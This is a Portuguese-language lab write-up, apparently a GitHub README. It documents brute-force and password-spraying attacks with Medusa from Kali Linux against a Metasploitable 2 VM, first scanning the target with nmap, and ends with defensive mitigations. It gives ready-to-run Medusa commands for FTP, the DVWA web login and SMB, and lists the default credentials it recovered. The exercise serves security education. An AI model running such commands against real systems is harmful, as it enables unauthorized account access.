# 🛡️ Auditoria de Segurança: Ataques de Força Bruta com Medusa e Kali Linux

Este repositório documenta a prática de laboratório realizada para demonstrar o funcionamento de ataques de força bruta e *password spraying* em ambientes controlados, utilizando a ferramenta **Medusa** no **Kali Linux**, além de apresentar as medidas defensivas para mitigar essas vulnerabilidades.

> ⚠️ **Aviso Legal:** Todos os testes descritos neste documento foram executados exclusivamente em ambiente de laboratório isolado e controlado para fins educacionais.

---

## 🖥️ Topologia e Ambiente de Teste

* **Máquina Atacante:** Kali Linux (`192.168.56.101`)
* **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`)
* **Configuração de Rede:** VirtualBox Host-Only Adapter (rede interna isolada)
* **Ferramentas Utilizadas:** `Nmap`, `Medusa`, Wordlists personalizadas / padrão do Kali

---

## 🔍 1. Reconhecimento (Varredura de Serviços)

O primeiro passo consistiu em mapear as portas abertas e identificar os serviços e versões ativos no alvo utilizando o **Nmap**:

```bash
nmap -sV 192.168.56.102
```

**Principais serviços identificados no alvo:**
* **Porta 21/tcp:** FTP (`vsftpd 2.3.4`)
* **Porta 80/tcp:** HTTP (`Apache httpd` hospedando a aplicação **DVWA**)
* **Porta 139/445/tcp:** SMB (`Samba smbd`)

---

## ⚔️ 2. Execução dos Testes com Medusa

### 2.1. Ataque de Força Bruta em FTP (Porta 21)
Teste de quebra de credenciais no serviço FTP utilizando listas de usuários e senhas:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M ftp
```
* **Resultado:** Credenciais válidas identificadas com sucesso (ex: `msfadmin:msfadmin`), permitindo acesso ao servidor de arquivos.

---

### 2.2. Automação em Formulário Web — DVWA (Porta 80)
Ataque automatizado contra a tela de autenticação web do *Damn Vulnerable Web Application* (DVWA) usando o módulo HTTP do Medusa:

```bash
medusa -h 192.168.56.102 -u admin -P senhas.txt -M http -m DIR:/dvwa/login.php -m FORM:"username=admin&password=&Login=Login" -m DENY-SIGNAL:"Login failed"
```
* **Resultado:** O Medusa identificou a senha válida (`password`) ao detectar a ausência da mensagem de erro `"Login failed"` na resposta HTTP.

---

### 2.3. Password Spraying em SMB (Porta 445)
Técnica utilizada para testar uma única senha comum contra múltiplos usuários simultaneamente, evitando bloqueios de conta por excesso de tentativas:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -p msfadmin -M smbnt
```
* **Resultado:** Validação das contas ativas no serviço Samba que utilizavam a senha testada.

---

## 🛡️ 3. Medidas de Mitigação e Defesa

Para proteger infraestruturas contra os ataques simulados neste laboratório, recomenda-se a aplicação das seguintes contramedidas:

1. **Política de Senhas Fortes:** Exigir senhas complexas (mínimo de 12 caracteres, misturando letras maiúsculas, minúsculas, números e símbolos) e proibir credenciais padrão.
2. **Bloqueio de Conta e Rate Limiting:** Limitar o número de tentativas de login falhas por IP ou usuário dentro de um intervalo de tempo (ex: uso do **Fail2Ban** no Linux).
3. **Autenticação Multifator (MFA):** Adicionar uma segunda camada de verificação além da senha em serviços críticos e aplicações web.
4. **Criptografia de Protocolos:** Substituir protocolos inseguros que trafegam credenciais em texto claro (como FTP e HTTP) por alternativas seguras (**SFTP/SSH** e **HTTPS**).
5. **Monitoramento e Logs:** Centralizar e monitorar logs de autenticação para detectar picos anômalos de falhas de login em tempo real.

---

## 👨‍💻 Autor

**Eduardo S. Souza**  
[Perfil no GitHub](https://github.com)
